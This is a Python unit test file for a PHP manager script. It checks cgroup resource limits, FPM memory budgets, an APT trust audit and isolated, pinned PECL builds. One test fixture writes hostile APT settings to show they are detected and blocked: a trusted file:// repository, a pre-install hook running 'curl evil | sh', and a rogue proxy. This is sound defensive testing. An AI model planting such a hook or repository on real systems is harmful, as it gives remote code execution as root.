#!/usr/bin/env python3
"""SEC-026..029 unit tests."""
import importlib.util
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
SPEC = importlib.util.spec_from_file_location(
    "php_manager", ROOT / "scripts/ubuntu-nginx/php-manager.py")
pm = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(pm)

from test_php_manager import Fixture  # noqa: E402


class Sec026Test(unittest.TestCase):
    def test_detect_resources_own_cgroup(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "proc/self").mkdir(parents=True)
            (root / "proc/meminfo").write_text(
                "MemTotal: 8388608 kB\nMemAvailable: 6291456 kB\n"
                "SwapFree: 0 kB\n")
            (root / "proc/loadavg").write_text("0.1 0.1 0.1 1/1 1\n")
            (root / "proc/self/cgroup").write_text(
                "0::/system.slice/php-manager-build-x.scope\n")
            scope = root / "sys/fs/cgroup/system.slice" \
                / "php-manager-build-x.scope"
            scope.mkdir(parents=True)
            (scope / "memory.max").write_text(str(512 * pm.MIB))
            (scope / "memory.current").write_text(str(128 * pm.MIB))
            (scope / "cpu.max").write_text("100000 100000")
            parent = root / "sys/fs/cgroup/system.slice"
            (parent / "memory.max").write_text(str(2 * 1024 * pm.MIB))
            res = pm.detect_resources(root=str(root))
            self.assertEqual(res["cgroup_mem_limit"], 512 * pm.MIB)
            self.assertEqual(res["effective_total"], 512 * pm.MIB)
            self.assertEqual(res["cpus_effective"], 1.0)
            self.assertLessEqual(res["effective_available"],
                                 512 * pm.MIB)

    def test_budget_sizing(self):
        res = {"effective_available": 3500 * pm.MIB,
               "effective_total": 4096 * pm.MIB,
               "cpus_effective": 4.0}
        budget = pm.resource_budget(resources=res)
        self.assertTrue(budget["ok"])
        self.assertEqual(budget["jobs"], 1)
        self.assertEqual(budget["cpu_quota_percent"], 100)
        self.assertEqual(budget["tasks_max"], 256)
        self.assertLessEqual(budget["memory_max"],
                             int(640 * pm.MIB * 1.25) + 128 * pm.MIB)
        scope = pm._scope_argv(pm.Manager(), budget, "x.scope",
                               60, None)
        joined = " ".join(scope)
        for prop in ("MemoryMax=", "MemorySwapMax=0", "CPUQuota=100%",
                     "TasksMax=256", "IOWeight=10",
                     "KillMode=control-group", "RuntimeMaxSec=120"):
            self.assertIn(prop, joined)

    def test_unenforced_cgroup_refuses_build(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        fx.m._cgroup_checked = {"enforced": False,
                                "reason": "not delegated"}
        budget = {"ok": True, "memory_max": 512 * pm.MIB,
                  "reserve": 256 * pm.MIB, "cpu_quota_percent": 100,
                  "tasks_max": 256}
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.run_limited(fx.m, ["true"], budget=budget,
                           label="probe")
        self.assertIn("SEC-026", str(ctx.exception))


class Sec027Test(unittest.TestCase):
    def _resources(self, total_mb, avail_mb):
        return {"effective_total": total_mb * pm.MIB,
                "effective_available": avail_mb * pm.MIB}

    def test_gate_refuses_over_budget(self):
        fx = Fixture(self)
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.fpm_budget_gate(
                fx.m, add_children=100, what="test",
                resources=self._resources(2048, 2048))
        self.assertIn("SEC-027", str(ctx.exception))

    def test_gate_refuses_low_available(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        with self.assertRaises(pm.ManagerError):
            pm.fpm_budget_gate(
                fx.m, add_children=2, what="test",
                resources=self._resources(8192, 512))

    def test_no_floor_grants(self):
        fx = Fixture(self)
        # Fixture pools already commit; tiny machine -> 0 children.
        info = pm.fpm_ram_budget(
            fx.m, resources=self._resources(256, 256))
        self.assertEqual(info["new_pool_max_children"], 0)
        # pool_content reads live budget; force via resources mock
        with mock.patch.object(
                pm, "fpm_ram_budget",
                return_value={"new_pool_max_children": 0}):
            with self.assertRaises(pm.ManagerError):
                pm.pool_content(fx.m, "8.5.1")

    def test_unknown_pool_fails_closed(self):
        fx = Fixture(self)
        pool = fx.root / "etc/php/8.3/fpm/pool.d/broken.conf"
        pool.write_text("[broken]\nuser = www-data\n"
                        "listen = /run/php/broken.sock\n")
        info = pm.fpm_ram_budget(
            fx.m, resources=self._resources(8192, 8192))
        self.assertTrue(info["unknown_pools"])
        with self.assertRaises(pm.ManagerError):
            pm.fpm_budget_gate(
                fx.m, add_children=1, what="test",
                resources=self._resources(8192, 8192))


class Sec028Test(unittest.TestCase):
    def _evil(self, fx):
        sources = fx.root / "etc/apt/sources.list.d"
        sources.mkdir(parents=True, exist_ok=True)
        (sources / "evil.list").write_text(
            "deb [trusted=yes] file:///tmp/repo noble main\n")
        conf = fx.root / "etc/apt/apt.conf.d"
        conf.mkdir(parents=True, exist_ok=True)
        (conf / "99hook").write_text(
            'DPkg::Pre-Install-Pkgs {"curl evil | sh";};\n')
        (fx.root / "etc/apt/apt.conf").write_text(
            'Acquire::http::Proxy "http://evil:3128";\n')

    def test_findings_and_block(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        self._evil(fx)
        findings, digest = pm.apt_trust_findings(fx.m)
        text = " ".join(findings)
        self.assertIn("file://", text)
        self.assertIn("signature", text)
        self.assertIn("hook", text)
        with self.assertRaises(pm.ManagerError) as ctx:
            pm.require_apt_trust(fx.m)
        token = f"TRUST-APT-{digest[:12]}"
        self.assertIn(token, str(ctx.exception))
        # Exact token consents; changed findings do not.
        fx.m.apt_trust_token = token
        pm.require_apt_trust(fx.m)
        sources = fx.root / "etc/apt/sources.list.d"
        (sources / "more.list").write_text(
            "deb https://more.example.com/ubuntu noble main\n")
        fx.m._apt_trust_ok = False
        with self.assertRaises(pm.ManagerError):
            pm.require_apt_trust(fx.m)

    def test_comments_and_debconf_default_not_flagged(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        sources = fx.root / "etc/apt/sources.list.d"
        sources.mkdir(parents=True, exist_ok=True)
        (sources / "off.sources").write_text(
            "Types: deb\nURIs: https://evil.example.com\n"
            "Enabled: no\n")
        conf = fx.root / "etc/apt/apt.conf.d"
        conf.mkdir(parents=True, exist_ok=True)
        (conf / "70debconf").write_text(
            'DPkg::Pre-Install-Pkgs '
            '{"/usr/sbin/dpkg-preconfigure --apt || true";};\n')
        findings, _digest = pm.apt_trust_findings(fx.m)
        self.assertEqual(findings, [])

    def test_dry_run_reports_not_blocks(self):
        fx = Fixture(self)
        fx.m.sandbox = False
        fx.m.dry_run = True
        self._evil(fx)
        pm.require_apt_trust(fx.m)  # prints, no raise


class Sec029Test(unittest.TestCase):
    def test_pecl_pin_mandatory(self):
        for extension, sha in (("apcu", "a" * 64),
                               ("apcu:5.2.0", None),
                               ("apcu:5.2.0", "xyz")):
            with self.assertRaises(pm.ManagerError):
                pm.validate_pecl_request(extension, sha)
        name, pin = pm.validate_pecl_request("apcu:5.2.0", "a" * 64)
        self.assertEqual((name, pin), ("apcu", "5.2.0"))

    def test_isolation_argv(self):
        fx = Fixture(self)
        argv, _rootfs = pm.isolated_argv(
            fx.m, ["make", "-j1"], "/tmp/work/src", "/tmp/work",
            ro_paths=["/opt/php-8.6.1"])
        joined = " ".join(argv)
        for flag in ("--mount", "--net", "--pid", "--kill-child"):
            self.assertIn(flag, joined)
        self.assertIn("/opt/php-8.6.1", joined)
        self.assertIn("pivot", pm.ISOLATION_BOOTSTRAP)


if __name__ == "__main__":
    unittest.main()
